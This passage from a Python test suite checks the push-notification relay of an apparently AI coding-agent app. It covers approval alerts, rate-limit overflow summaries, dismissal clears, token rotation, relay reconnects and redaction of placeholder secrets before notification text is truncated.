            now[0] += 1.0
            fake.requests.clear()
            futures: list[asyncio.Future[str]] = []
            for i in range(10):
                s = await db.create_session(title=f"Burst {i}", workspace_path=str(tmp_path), model_id="m")
                await work.created(s)
                appr = _approval("npm test", sid=s.id, aid=f"b{i}", sandboxed=True)
                futures.append(await agent.wait_for_approval(appr, f"r{i}"))
                await db.create_approval(appr)
                await agent.broadcaster.broadcast(s.id, {"type": "approval_required", "approval": appr.model_dump()})

            await _until(lambda: len(fake.requests) == 6 and len(notif._overflow.get(dev_id, ())) == 4)
            await asyncio.sleep(0.05)
            assert len(fake.requests) == 6

            # After the window expires, the remaining 4 collapse into one summary alert.
            now[0] += 0.25
            await _until(lambda: len(fake.requests) == 7)
            summary = _decrypt_box(fake.requests[6]["body"]["box"], cfg, phone_priv, dev_id)
            assert summary["body"] == words.many_need_you(4)
            assert summary["badge"] == 10
            for fut in futures:
                fut.cancel()
        finally:
            await notif.close()
            await work.close()


async def test_always_allow_multi_dismissal_and_silent_clear(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    async with FakePushServer(apns_configured=True) as fake:
        monkeypatch.setenv("HYPERGRAVITY_PUSH_URL", fake.url)
        monkeypatch.setattr(notif_module, "CLEAR_COALESCE_SECONDS", 0.05)
        monkeypatch.setattr(notif_module, "CLEAR_CAP_SECONDS", 0.05)

        cfg, db, agent, work, devices, notif, phone_priv, dev_id = _make_harness(tmp_path, fake.url)
        await db.init()
        await notif.start()
        try:
            await notif.register(dev_id, PushRegistrationRequest(apns_token=APNS_TOKEN, level="needs_you"))
            s1 = await db.create_session(title="One", workspace_path=str(tmp_path), model_id="m")
            s2 = await db.create_session(title="Two", workspace_path=str(tmp_path), model_id="m")
            await work.created(s1)
            await work.created(s2)

            a1 = _approval("npm test", sid=s1.id, aid="m1", sandboxed=True)
            a2 = _approval("npm test", sid=s2.id, aid="m2", sandboxed=True)
            f1 = await agent.wait_for_approval(a1, "r1")
            f2 = await agent.wait_for_approval(a2, "r2")
            await db.create_approval(a1)
            await db.create_approval(a2)
            await agent.broadcaster.broadcast(s1.id, {"type": "approval_required", "approval": a1.model_dump()})
            await agent.broadcaster.broadcast(s2.id, {"type": "approval_required", "approval": a2.model_dump()})
            await _until(lambda: sum(1 for r in fake.requests if r["body"]["push_type"] == "alert") == 2)

            outcome = await agent.resolve_approval("m1", "approve_always", expected_session_id=s1.id)
            assert outcome.ok
            assert f1.result() == "approve_always"
            assert f2.result() == "approve"

            await _until(lambda: any(r["body"]["push_type"] == "background" for r in fake.requests))
            clear_req = next(r for r in fake.requests if r["body"]["push_type"] == "background")
            clear_payload = _decrypt_box(clear_req["body"]["box"], cfg, phone_priv, dev_id)
            assert clear_payload["kind"] == "clear"
            assert set(clear_payload["dismiss_ids"]) == {"approval:m1", "approval:m2"}
            assert clear_payload["badge"] == 0
        finally:
            await notif.close()
            await work.close()


async def test_410_removes_token_and_404_room_not_ready_retries_once(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    async with FakePushServer(apns_configured=True) as fake:
        monkeypatch.setenv("HYPERGRAVITY_PUSH_URL", fake.url)
        relay = FakeRelayControl(fake.url)
        cfg, db, agent, work, devices, notif, phone_priv, dev_id = _make_harness(
            tmp_path, fake.url, relay=relay
        )
        await db.init()
        await notif.start()
        try:
            await notif.register(
                dev_id,
                PushRegistrationRequest(
                    apns_token=APNS_TOKEN,
                    live_activity_token=LIVE_TOKEN,
                    level="needs_you",
                ),
            )
            s1 = await db.create_session(title="Retry test", workspace_path=str(tmp_path), model_id="m")
            await work.created(s1)

            # 404 room_not_ready triggers one reconnect and one retry.
            attempts = [0]

            def room_then_ok(req: dict[str, Any]) -> tuple[int, dict[str, Any]]:
                if req["body"]["push_type"] == "alert":
                    attempts[0] += 1
                    if attempts[0] == 1:
                        return 404, {"status": "room_not_ready"}
                return 200, {"status": "sent"}

            fake.respond = room_then_ok
            a1 = _approval("npm test", sid=s1.id, aid="r1", sandboxed=True)
            f1 = await agent.wait_for_approval(a1, "run1")
            await db.create_approval(a1)
            await agent.broadcaster.broadcast(s1.id, {"type": "approval_required", "approval": a1.model_dump()})
            await _until(lambda: attempts[0] == 2)
            assert relay.reconnect_calls == 1
            f1.cancel()
            await agent.broadcaster.broadcast(s1.id, {"type": "approval_cancelled", "approval_id": "r1"})

            # 410 unregistered clears only apns_token while keeping live_activity_token.
            fake.respond = lambda req: (
                (410, {"status": "unregistered"})
                if req["body"]["push_type"] == "alert"
                else (200, {"status": "sent"})
            )
            a2 = _approval("npm test", sid=s1.id, aid="r2", sandboxed=True)
            f2 = await agent.wait_for_approval(a2, "run2")
            await db.create_approval(a2)
            await agent.broadcaster.broadcast(s1.id, {"type": "approval_required", "approval": a2.model_dump()})
            await _until(
                lambda: (row := notif._devices.get(dev_id)) is not None and row["apns_token"] is None
            )
            stored = await db.get_device_push(dev_id)
            assert stored is not None
            assert stored["apns_token"] is None
            assert stored["live_activity_token"] == LIVE_TOKEN
            f2.cancel()
        finally:
            await notif.close()
            await work.close()


async def test_relay_health_probe_caches_apns_configured(tmp_path: Path) -> None:
    async with FakePushServer(apns_configured=True) as fake:
        cfg = load_or_create_config(tmp_path / "config.json")
        relay = Relay(lambda *_: None, Devices(cfg), cfg, fake.url)  # type: ignore[arg-type]
        assert await relay.probe_health() is True
        assert relay.apns_configured is True and relay.apns_probed is True
        fake.apns_configured = False
        assert await relay.probe_health() is False
        assert relay.apns_configured is False


async def test_failed_or_unready_send_preserves_dedup_slots_and_dismiss_ids(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    async with FakePushServer(apns_configured=True) as fake:
        monkeypatch.setenv("HYPERGRAVITY_PUSH_URL", fake.url)
        monkeypatch.setattr(notif_module, "CLEAR_COALESCE_SECONDS", 0.03)
        monkeypatch.setattr(notif_module, "CLEAR_CAP_SECONDS", 0.03)
        cfg, db, agent, work, devices, notif, phone_priv, dev_id = _make_harness(tmp_path, fake.url)
        await db.init()
        await notif.start()
        try:
            await notif.register(dev_id, PushRegistrationRequest(apns_token=APNS_TOKEN, level="needs_you"))
            s1 = await db.create_session(title="Retry me", workspace_path=str(tmp_path), model_id="m")
            await work.created(s1)

            # Mac-active suppression writes no open dedup row.
            notif.report_presence("mac", active=True, session_id=s1.id, idle_seconds=1)
            a_sup = _approval("npm test", sid=s1.id, aid="sup1", sandboxed=True)
            f_sup = await agent.wait_for_approval(a_sup, "rsup")
            await db.create_approval(a_sup)
            await agent.broadcaster.broadcast(s1.id, {"type": "approval_required", "approval": a_sup.model_dump()})
            await asyncio.sleep(0.08)
            assert await db.list_unresolved_notification_events(s1.id) == []
            f_sup.cancel()
            await agent.broadcaster.broadcast(s1.id, {"type": "approval_cancelled", "approval_id": "sup1"})

            # Failed 503 send preserves dedup row, rate-cap slot, and pending dismiss_ids.
            notif.report_presence("mac", active=False)
            notif._pending_dismiss[dev_id] = ["approval:old"]
            fake.respond = lambda req: (503, {"status": "not_configured"})
            a1 = _approval("npm test", sid=s1.id, aid="u1", sandboxed=True)
            f1 = await agent.wait_for_approval(a1, "r1")
            await db.create_approval(a1)
            await agent.broadcaster.broadcast(s1.id, {"type": "approval_required", "approval": a1.model_dump()})
            await _until(lambda: len(fake.requests) >= 1)
            await asyncio.sleep(0.08)
            assert notif.is_push_ready() is False
            assert await db.list_unresolved_notification_events(s1.id) == []
            assert notif._pending_dismiss.get(dev_id) == ["approval:old"]
            assert not notif._sent_min.get(dev_id)

            # Failed _flush_clear re-probes /health automatically, keeps dismiss_ids, and does not advance _last_clear_push.
            fake.respond = lambda req: (500, {"status": "error"})
            await notif._flush_clear(dev_id, 0.0)
            assert notif.is_push_ready() is True
            assert notif._pending_dismiss.get(dev_id) == ["approval:old"]
            assert dev_id not in notif._last_clear_push

            # Once relay recovers, retrying delivers u1 and includes approval:old.
            fake.requests.clear()
            fake.respond = lambda req: (200, {"status": "sent"})
            await notif.on_work(s1, work.work_for(agent.with_status(s1)))
            await _until(lambda: len(fake.requests) == 1)
            payload = _decrypt_box(fake.requests[0]["body"]["box"], cfg, phone_priv, dev_id)
            assert payload["event_id"] == "approval:u1"
            assert "approval:old" in payload["dismiss_ids"]
            await _until(lambda: not notif._pending_dismiss.get(dev_id))
            f1.cancel()

            # _flush_overflow with only resolved items consumes no rate-cap slot.
            notif._sent_min[dev_id].clear()
            notif._sent_hour[dev_id].clear()
            notif._overflow[dev_id] = [notif_module._OverflowItem("approval:gone", s1.id, "needs_you")]
            await notif._flush_overflow(dev_id, 0.0)
            assert not notif._sent_min.get(dev_id)
        finally:
            await notif.close()
            await work.close()


async def test_concurrent_on_work_keeps_newer_coalesced_event(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    async with FakePushServer(apns_configured=True) as fake:
        monkeypatch.setenv("HYPERGRAVITY_PUSH_URL", fake.url)
        monkeypatch.setattr(notif_module, "COALESCE_SECONDS", 0.08)
        cfg, db, agent, work, devices, notif, phone_priv, dev_id = _make_harness(tmp_path, fake.url)
        await db.init()
        await notif.start()
        try:
            await notif.register(dev_id, PushRegistrationRequest(apns_token=APNS_TOKEN, level="also_ready"))
            sc = await db.create_session(title="Race", workspace_path=str(tmp_path), model_id="m")
            await work.created(sc)
            await db.begin_run(sc.id, "2026-12-25T10:00:00Z")
            await db.end_run(sc.id, "error", "First failure.")
            sc_e1 = await db.get_session(sc.id) or sc
            work.is_news(sc.id)
            work_e1 = work.work_for(sc_e1)

            entered = asyncio.Event()
            release = asyncio.Event()
            real_resolve = db.resolve_session_notification_events
            first = [True]

            async def gated_resolve(session_id: str, **kwargs: Any) -> list[str]:
                if first[0]:
                    first[0] = False
                    entered.set()
                    await release.wait()
                return await real_resolve(session_id, **kwargs)

            monkeypatch.setattr(db, "resolve_session_notification_events", gated_resolve)
            t1 = asyncio.create_task(notif.on_work(sc_e1, work_e1))
            await entered.wait()

            await db.begin_run(sc.id, "2026-12-25T10:00:05Z")
            await db.end_run(sc.id, "completed")
            sc_e2 = await db.get_session(sc.id) or sc
            work.is_news(sc.id)
            work_e2 = work.work_for(sc_e2)
            t2 = asyncio.create_task(notif.on_work(sc_e2, work_e2))
            await asyncio.sleep(0.02)
            release.set()
            await asyncio.gather(t1, t2)

            await _until(lambda: len(fake.requests) == 1)
            await asyncio.sleep(0.12)
            assert len(fake.requests) == 1
            payload = _decrypt_box(fake.requests[0]["body"]["box"], cfg, phone_priv, dev_id)
            assert payload["event_id"] == work_e2.event_id
        finally:
            await notif.close()
            await work.close()


async def test_an_agent_that_helps_another_one_only_rings_when_it_asks(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    async with FakePushServer(apns_configured=True) as fake:
        monkeypatch.setenv("HYPERGRAVITY_PUSH_URL", fake.url)
        monkeypatch.setattr(notif_module, "COALESCE_SECONDS", 0.02)
        cfg, db, agent, work, devices, notif, phone_priv, dev_id = _make_harness(tmp_path, fake.url)
        await db.init()
        await notif.start()
        try:
            await notif.register(dev_id, PushRegistrationRequest(apns_token=APNS_TOKEN, level="also_ready"))
            rung = []
            for helper_of in (None, "asker"):
                session = await db.create_session(
                    title="Tests", workspace_path=str(tmp_path), model_id="m", helper_of=helper_of
                )
                await work.created(session)
                await db.begin_run(session.id, "2026-12-27T10:00:00Z")
                await db.end_run(session.id, "completed")
                session = await db.get_session(session.id) or session
                work.is_news(session.id)
                ended = work.work_for(session)
                assert ended.event_id is not None and ended.state == "ready"
                await notif.on_work(session, ended)
                # Include the coalesced send and its HTTP response, even on a busy helper.
                await asyncio.gather(*notif._tasks)
                rung.append(len(fake.requests))
            assert rung == [1, 1]

            # Dispatch reloads the work. Give it a real question to find.
            question = UserQuestion(id="q1", session_id=session.id, tool_call_id="t1",
                                    question="Which folder?", created_at=utc_now())
            answer = await agent.wait_for_answer(question, "run")
            try:
                await db.create_question(question)
                await agent.broadcaster.broadcast(
                    session.id, {"type": "question_required", "question": question.model_dump()}
                )
                await _until(lambda: len(fake.requests) == 2)
                payload = _decrypt_box(fake.requests[1]["body"]["box"], cfg, phone_priv, dev_id)
                assert payload["event_id"] == "question:q1"
            finally:
                answer.cancel()
        finally:
            await notif.close()
            await work.close()


async def test_live_active_resets_and_partial_registration_preserves_fields(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    async with FakePushServer(apns_configured=True) as fake:
        monkeypatch.setenv("HYPERGRAVITY_PUSH_URL", fake.url)
        cfg, db, agent, work, devices, notif, phone_priv, dev_id = _make_harness(tmp_path, fake.url)
        await db.init()
        await notif.start()
        try:
            # Partial PUT preserves environment and level.
            await notif.register(
                dev_id,
                PushRegistrationRequest(
                    apns_token=APNS_TOKEN,
                    environment="sandbox",
                    level="also_ready",
                ),
            )
            await notif.register(
                dev_id,
                PushRegistrationRequest(
                    live_activity_token=LIVE_TOKEN,
                    live_activity_start_token=START_TOKEN,
                ),
            )
            stored = await db.get_device_push(dev_id)
            assert stored is not None
            assert stored["environment"] == "sandbox"
            assert stored["level"] == "also_ready"
            assert stored["apns_token"] == APNS_TOKEN
            assert notif._live_active[dev_id] is True

            # Clearing live_activity_token resets _live_active so start token works again.
            await notif.register(dev_id, PushRegistrationRequest(live_activity_token=None))
            assert notif._live_active[dev_id] is False

            s1 = await db.create_session(title="Live", workspace_path=str(tmp_path), model_id="m")
            await work.created(s1)
            a1 = _approval("npm test", sid=s1.id, aid="la1", sandboxed=True)
            f1 = await agent.wait_for_approval(a1, "r1")
            await db.create_approval(a1)
            await agent.broadcaster.broadcast(s1.id, {"type": "approval_required", "approval": a1.model_dump()})
            await _until(
                lambda: notif._live_active.get(dev_id) is True
                and sum(1 for r in fake.requests if r["body"]["push_type"] == "liveactivity") == 1
            )
            assert fake.requests[0]["body"]["live_event"] == "start" or any(
                r["body"]["push_type"] == "liveactivity" and r["body"]["live_event"] == "start"
                for r in fake.requests
            )

            # Going idle with start-only token resets _live_active so the next work sends start again.
            f1.cancel()
            await agent.broadcaster.broadcast(s1.id, {"type": "approval_cancelled", "approval_id": "la1"})
            await _until(lambda: notif._live_active.get(dev_id) is False)

            a2 = _approval("npm test", sid=s1.id, aid="la2", sandboxed=True)
            f2 = await agent.wait_for_approval(a2, "r2")
            await db.create_approval(a2)
            await agent.broadcaster.broadcast(s1.id, {"type": "approval_required", "approval": a2.model_dump()})
            await _until(
                lambda: sum(
                    1
                    for r in fake.requests
                    if r["body"]["push_type"] == "liveactivity" and r["body"]["live_event"] == "start"
                )
                == 2
            )
            f2.cancel()
        finally:
            await notif.close()
            await work.close()


async def test_room_reconnect_and_delayed_health_probe(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(relay_module, "HEALTH_PROBE_DELAY", 0.03)
    monkeypatch.setattr(relay_module, "FIRST_PAUSE", 0.02)
    monkeypatch.setattr(relay_module, "LONGEST_PAUSE", 0.1)
    refuse = [False]
    stall_ws = [False]
    release_stall = asyncio.Event()

    async def process_request(_: Any, request: Any) -> Response | None:
        if request.path == "/health":
            raw = json.dumps({"status": "ok", "apns_configured": True}).encode("utf-8")
            return Response(
                200,
                "OK",
                Headers({"Content-Type": "application/json", "Content-Length": str(len(raw))}),
                raw,
            )
        if refuse[0]:
            return Response(403, "Forbidden", Headers())
        if stall_ws[0]:
            await release_stall.wait()
        return None

    async def handler(socket: Any) -> None:
        async for _ in socket:
            pass

    async with websockets.serve(handler, "127.0.0.1", 0, process_request=process_request) as server:
        port = next(iter(server.sockets)).getsockname()[1]
        cfg = load_or_create_config(tmp_path / "config.json")
        relay = Relay(lambda *_: None, Devices(cfg), cfg, f"http://127.0.0.1:{port}")  # type: ignore[arg-type]
        relay.start()
        try:
            await _until(lambda: relay.connected and relay.apns_configured)
            before_gen = relay._connect_gen
            assert await relay.reconnect(timeout=2.0) is True
            assert relay._connect_gen > before_gen

            # HTTP 403 parks the room and wakes reconnect() promptly instead of waiting for timeout.
            refuse[0] = True
            started = time.monotonic()
            assert await relay.reconnect(timeout=5.0) is False
            assert time.monotonic() - started < 1.5
            assert relay.parked_reason == "room_auth_mismatch"
        finally:
            await relay.stop()

        # stop() wakes an in-flight reconnect() promptly.
        refuse[0] = False
        stall_ws[0] = True
        relay2 = Relay(lambda *_: None, Devices(cfg), cfg, f"http://127.0.0.1:{port}")  # type: ignore[arg-type]
        relay2.start()
        await asyncio.sleep(0.02)
        started = time.monotonic()
        task = asyncio.create_task(relay2.reconnect(timeout=5.0))
        await asyncio.sleep(0.03)
        await relay2.stop()
        release_stall.set()
        assert await task is False
        assert time.monotonic() - started < 1.5


def _wrapped_apns_size(req_body: dict[str, Any]) -> int:
    if req_body["push_type"] == "alert":
        apns = {
            "aps": {
                "mutable-content": 1,
                "alert": {"title": "Hypergravity", "body": "Open to view update."},
                "sound": "default",
            },
            "box": req_body["box"],
        }
    else:
        apns = {"aps": {"content-available": 1}, "box": req_body["box"]}
    return len(json.dumps(apns, separators=(",", ":")).encode("utf-8"))


async def test_pending_dismiss_chunks_under_apns_limit_and_handles_413(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    async with FakePushServer(apns_configured=True) as fake:
        monkeypatch.setenv("HYPERGRAVITY_PUSH_URL", fake.url)
        monkeypatch.setattr(notif_module, "CLEAR_COALESCE_SECONDS", 0.02)
        monkeypatch.setattr(notif_module, "CLEAR_CAP_SECONDS", 0.02)

        def enforce_4096(req: dict[str, Any]) -> tuple[int, dict[str, Any]]:
            if _wrapped_apns_size(req["body"]) > 4096:
                return 413, {"status": "payload_too_large"}
            return 200, {"status": "sent"}

        fake.respond = enforce_4096
        cfg, db, agent, work, devices, notif, phone_priv, dev_id = _make_harness(tmp_path, fake.url)
        await db.init()
        await notif.start()
        try:
            await notif.register(dev_id, PushRegistrationRequest(apns_token=APNS_TOKEN, level="needs_you"))
            backlog = [
                f"work:550e8400-e29b-41d4-a716-{i:012d}:checks_failed:{i:012x}"
                for i in range(80)
            ]
            notif._pending_dismiss[dev_id] = list(backlog)

            s1 = await db.create_session(title="Backlog", workspace_path=str(tmp_path), model_id="m")
            await work.created(s1)
            a1 = _approval("npm test", sid=s1.id, aid="bk1", sandboxed=True)
            f1 = await agent.wait_for_approval(a1, "rbk1")
            await db.create_approval(a1)
            await agent.broadcaster.broadcast(s1.id, {"type": "approval_required", "approval": a1.model_dump()})

            await _until(lambda: not notif._pending_dismiss.get(dev_id))
            assert len(fake.requests) >= 3
            seen_dismiss: set[str] = set()
            for req in fake.requests:
                assert _wrapped_apns_size(req["body"]) <= 4096
                dec = _decrypt_box(req["body"]["box"], cfg, phone_priv, dev_id)
                seen_dismiss.update(dec["dismiss_ids"])
            assert seen_dismiss == set(backlog)
            f1.cancel()

            # A forced 413 on a clear push drops excess oldest IDs instead of wedging forever.
            forced = [f"approval:force-{i}" for i in range(10)]
            notif._pending_dismiss[dev_id] = list(forced)
            fake.respond = lambda req: (413, {"status": "payload_too_large"})
            await notif._flush_clear(dev_id, 0.0)
            remaining = notif._pending_dismiss.get(dev_id, [])
            assert len(remaining) < len(forced)
        finally:
            await notif.close()
            await work.close()


async def test_delayed_410_for_old_token_keeps_rotated_token(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    old_apns = "11" * 32
    new_apns = "22" * 32
    old_live = "33" * 16
    new_live = "44" * 16

    async with FakePushServer(apns_configured=True) as fake:
        monkeypatch.setenv("HYPERGRAVITY_PUSH_URL", fake.url)
        cfg, db, agent, work, devices, notif, phone_priv, dev_id = _make_harness(tmp_path, fake.url)
        await db.init()
        await notif.start()
        try:
            await notif.register(
                dev_id,
                PushRegistrationRequest(
                    apns_token=old_apns,
                    live_activity_token=old_live,
                    level="needs_you",
                ),
            )
            entered = asyncio.Event()
            release = asyncio.Event()
            held_tokens = {old_apns, old_live}

            async def pause_old(req: dict[str, Any]) -> None:
                if req["body"]["apns_token"] in held_tokens:
                    entered.set()
                    await release.wait()

            fake.before_respond = pause_old
            fake.respond = lambda req: (
                (410, {"status": "unregistered"})
                if req["body"]["apns_token"] in held_tokens
                else (200, {"status": "sent"})
            )

            s1 = await db.create_session(title="Rotate", workspace_path=str(tmp_path), model_id="m")
            await work.created(s1)
            a1 = _approval("npm test", sid=s1.id, aid="rot1", sandboxed=True)
            f1 = await agent.wait_for_approval(a1, "rrot1")
            await db.create_approval(a1)
            await agent.broadcaster.broadcast(s1.id, {"type": "approval_required", "approval": a1.model_dump()})
            await _until(lambda: {r["body"]["apns_token"] for r in fake.requests} >= held_tokens)

            # Rotate both tokens while old requests are in flight, then let the stale 410s return.
            await notif.register(
                dev_id,
                PushRegistrationRequest(
                    apns_token=new_apns,
                    live_activity_token=new_live,
                    level="needs_you",
                ),
            )
            release.set()
            await asyncio.sleep(0.1)

            stored = await db.get_device_push(dev_id)
            assert stored is not None
            assert stored["apns_token"] == new_apns
            assert stored["live_activity_token"] == new_live
            assert notif._devices[dev_id]["apns_token"] == new_apns
            assert notif._devices[dev_id]["live_activity_token"] == new_live
            assert notif._live_active[dev_id] is True
            f1.cancel()
        finally:
            await notif.close()
            await work.close()


async def test_overflow_requeues_splits_ready_dismisses_summary_and_clears_suppressed(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    now = [200.0]
    async with FakePushServer(apns_configured=True) as fake:
        monkeypatch.setenv("HYPERGRAVITY_PUSH_URL", fake.url)
        monkeypatch.setattr(notif_module, "COALESCE_SECONDS", 0.02)
        monkeypatch.setattr(notif_module, "DEVICE_MIN_WINDOW", 0.1)
        monkeypatch.setattr(notif_module, "CLEAR_COALESCE_SECONDS", 0.02)
        monkeypatch.setattr(notif_module, "CLEAR_CAP_SECONDS", 0.02)

        cfg, db, agent, work, devices, notif, phone_priv, dev_id = _make_harness(
            tmp_path, fake.url, clock=lambda: now[0]
        )
        await db.init()
        await notif.start()
        try:
            await notif.register(dev_id, PushRegistrationRequest(apns_token=APNS_TOKEN, level="also_ready"))

            # Fill all 6 device slots.
            futures: list[asyncio.Future[str]] = []
            for i in range(6):
                s = await db.create_session(title=f"Cap {i}", workspace_path=str(tmp_path), model_id="m")
                await work.created(s)
                appr = _approval("npm test", sid=s.id, aid=f"c{i}", sandboxed=True)
                futures.append(await agent.wait_for_approval(appr, f"rc{i}"))
                await db.create_approval(appr)
                await agent.broadcaster.broadcast(s.id, {"type": "approval_required", "approval": appr.model_dump()})
            await _until(lambda: len(fake.requests) == 6)

            # Queue 3 more needs_you approvals and 1 ready event.
            overflow_sessions: list[str] = []
            for i in range(3):
                s = await db.create_session(title=f"Over {i}", workspace_path=str(tmp_path), model_id="m")
                overflow_sessions.append(s.id)
                await work.created(s)
                appr = _approval("npm test", sid=s.id, aid=f"o{i}", sandboxed=True)
                futures.append(await agent.wait_for_approval(appr, f"ro{i}"))
                await db.create_approval(appr)
                await agent.broadcaster.broadcast(s.id, {"type": "approval_required", "approval": appr.model_dump()})

            sr = await db.create_session(title="Ready over", workspace_path=str(tmp_path), model_id="m")
            await work.created(sr)
            await db.begin_run(sr.id, "2026-12-25T10:00:00Z")
            await db.end_run(sr.id, "completed")
            sr = await db.get_session(sr.id) or sr
            work.is_news(sr.id)
            await notif.on_work(sr, work.work_for(sr))
            await _until(lambda: len(notif._overflow.get(dev_id, ())) == 4)

            # Failed summary send refunds the slot and puts all 4 items back in overflow.
            fake.requests.clear()
            fake.respond = lambda req: (500, {"status": "error"})
            now[0] += 0.2
            await _until(lambda: len(fake.requests) >= 1)
            await asyncio.sleep(0.03)
            assert len(notif._overflow.get(dev_id, ())) == 4
            assert not notif._sent_min.get(dev_id)

            # Recovery sends needs_you summary first, then ready summary without dropping it.
            fake.requests.clear()
            fake.respond = lambda req: (200, {"status": "sent"})
            await _until(lambda: len(fake.requests) >= 2)
            need_summary = _decrypt_box(fake.requests[0]["body"]["box"], cfg, phone_priv, dev_id)
            assert need_summary["why"] == "summary_needs_you"
            assert need_summary["body"] == words.many_need_you(3)
            summary_id = need_summary["event_id"]

            ready_summary = _decrypt_box(fake.requests[1]["body"]["box"], cfg, phone_priv, dev_id)
            assert ready_summary["why"] == "summary_ready"
            assert ready_summary["body"] == words.many_ready(1)

            # Resolving covered approvals dismisses the summary only once all 3 are resolved.
            fake.requests.clear()
            await notif.on_events_resolved(["approval:o0"], session_id=overflow_sessions[0])
            await notif.on_events_resolved(["approval:o1"], session_id=overflow_sessions[1])
            await _until(lambda: any(r["body"]["push_type"] == "background" for r in fake.requests))
            first_clears = {
                eid
                for r in fake.requests
                if r["body"]["push_type"] == "background"
                for eid in _decrypt_box(r["body"]["box"], cfg, phone_priv, dev_id)["dismiss_ids"]
            }
            assert summary_id not in first_clears

            fake.requests.clear()
            await notif.on_events_resolved(["approval:o2"], session_id=overflow_sessions[2])
            await _until(lambda: any(r["body"]["push_type"] == "background" for r in fake.requests))
            last_clears = {
                eid
                for r in fake.requests
                if r["body"]["push_type"] == "background"
                for eid in _decrypt_box(r["body"]["box"], cfg, phone_priv, dev_id)["dismiss_ids"]
            }
            assert summary_id in last_clears

            # Activity-suppressed overflow event is removed from notification_events so it can fire later.
            now[0] += 1.0
            notif._sent_min[dev_id].clear()
            notif._sent_hour[dev_id].clear()
            fake.requests.clear()
            for i in range(6):
                s = await db.create_session(title=f"Cap2 {i}", workspace_path=str(tmp_path), model_id="m")
                await work.created(s)
                appr = _approval("npm test", sid=s.id, aid=f"d{i}", sandboxed=True)
                futures.append(await agent.wait_for_approval(appr, f"rd{i}"))
                await db.create_approval(appr)
                await agent.broadcaster.broadcast(s.id, {"type": "approval_required", "approval": appr.model_dump()})
            await _until(lambda: len(fake.requests) == 6)

            s_sup = await db.create_session(title="Suppressed", workspace_path=str(tmp_path), model_id="m")
            await work.created(s_sup)
            a_sup = _approval("npm test", sid=s_sup.id, aid="sup_o", sandboxed=True)
            futures.append(await agent.wait_for_approval(a_sup, "rsup_o"))
            await db.create_approval(a_sup)
            await agent.broadcaster.broadcast(s_sup.id, {"type": "approval_required", "approval": a_sup.model_dump()})
            await _until(lambda: len(notif._overflow.get(dev_id, ())) == 1)

            notif.report_presence("mac", active=True, session_id=s_sup.id, idle_seconds=5)
            now[0] += 0.2
            await _until(lambda: not notif._overflow.get(dev_id) and not notif._unseen_overflow_events)
            assert await db.list_unresolved_notification_events(s_sup.id) == []
            for fut in futures:
                fut.cancel()
        finally:
            await notif.close()
            await work.close()


async def test_secret_scrubbed_before_truncation_and_question_loads_nets(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    project = tmp_path / "scrub-proj"
    project.mkdir()
    secret = "correcthorsebatterystaple"
    (project / ".env").write_text(f"DB_PASS={secret}\nAPI_SECRET=winter2026\n")

    async with FakePushServer(apns_configured=True) as fake:
        monkeypatch.setenv("HYPERGRAVITY_PUSH_URL", fake.url)
        cfg, db, agent, work, devices, notif, phone_priv, dev_id = _make_harness(tmp_path, fake.url)
        await db.init()
        await notif.start()
        try:
            # Failed run detail with long prefix before secret must redact before 60-char truncation.
            s1 = await db.create_session(title="Fail", workspace_path=str(project), model_id="m")
            await work.created(s1)
            await agent.nets.begin(s1.id, str(project))
            await db.begin_run(s1.id, "2026-12-25T10:00:00Z")
            await db.end_run(s1.id, "error", f"https://api-stage.example.com/v1/auth/{secret}")
            s1 = await db.get_session(s1.id) or s1
            failed_work = work.work_for(s1)
            assert "correcthorse" not in failed_work.line
            assert secret not in failed_work.line

            # Approval command with long prefix before secret must redact before truncation.
            a1 = _approval(f"echo https://api-stage.example.com/v1/auth/{secret}", sid=s1.id, aid="sc1")
            f1 = await agent.wait_for_approval(a1, "rsc1")
            await db.create_approval(a1)
            await agent.broadcaster.broadcast(s1.id, {"type": "approval_required", "approval": a1.model_dump()})
            await _until(lambda: work.work_for(agent.with_status(s1)).why == "approval")
            appr_work = work.work_for(agent.with_status(s1))
            assert "correcthorse" not in appr_work.line
            assert appr_work.asks is not None and appr_work.asks.fits_banner is False
            f1.cancel()

            # Active tool_call command longer than 60 chars must redact before truncation.
            work.live(s1.id).asking.clear()
            work.live(s1.id).steps["t_long"] = (
                ToolCallItem(
                    id="t_long",
                    name="run_command",
                    arguments_json=json.dumps({"command": f"echo {'a' * 55} {secret}"}),
                ),
                time.time(),
            )
            s1_active = s1.model_copy(update={"is_active": True, "active_state": "running_tool"})
            assert "correcthorse" not in work.work_for(s1_active).line

            # question_required loads session nets before redacting a plain .env value.
            s2 = await db.create_session(title="Ask", workspace_path=str(project), model_id="m")
            await work.created(s2)
            assert not agent.nets.knows(s2.id)
            q = UserQuestion(
                id="q_sec",
                session_id=s2.id,
                tool_call_id="tq1",
                question="Should we keep winter2026 in config?",
                created_at=utc_now(),
            )
            qf = await agent.wait_for_answer(q, "rq1")
            await db.create_question(q)
            await agent.broadcaster.broadcast(s2.id, {"type": "question_required", "question": q.model_dump()})
            await _until(lambda: work.work_for(agent.with_status(s2)).why == "question")
            assert "winter2026" not in work.work_for(agent.with_status(s2)).line
            qf.cancel()
        finally:
            await notif.close()
            await work.close()


async def test_dispatch_event_aborts_if_resolved_or_deleted_during_scrub(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    async with FakePushServer(apns_configured=True) as fake:
        monkeypatch.setenv("HYPERGRAVITY_PUSH_URL", fake.url)
        monkeypatch.setattr(notif_module, "CLEAR_COALESCE_SECONDS", 0.02)
        monkeypatch.setattr(notif_module, "CLEAR_CAP_SECONDS", 0.02)
        cfg, db, agent, work, devices, notif, phone_priv, dev_id = _make_harness(tmp_path, fake.url)
        await db.init()
        await notif.start()
        try:
            await notif.register(dev_id, PushRegistrationRequest(apns_token=APNS_TOKEN, level="needs_you"))
            real_scrub = notif.scrub
            entered = asyncio.Event()
            release = asyncio.Event()
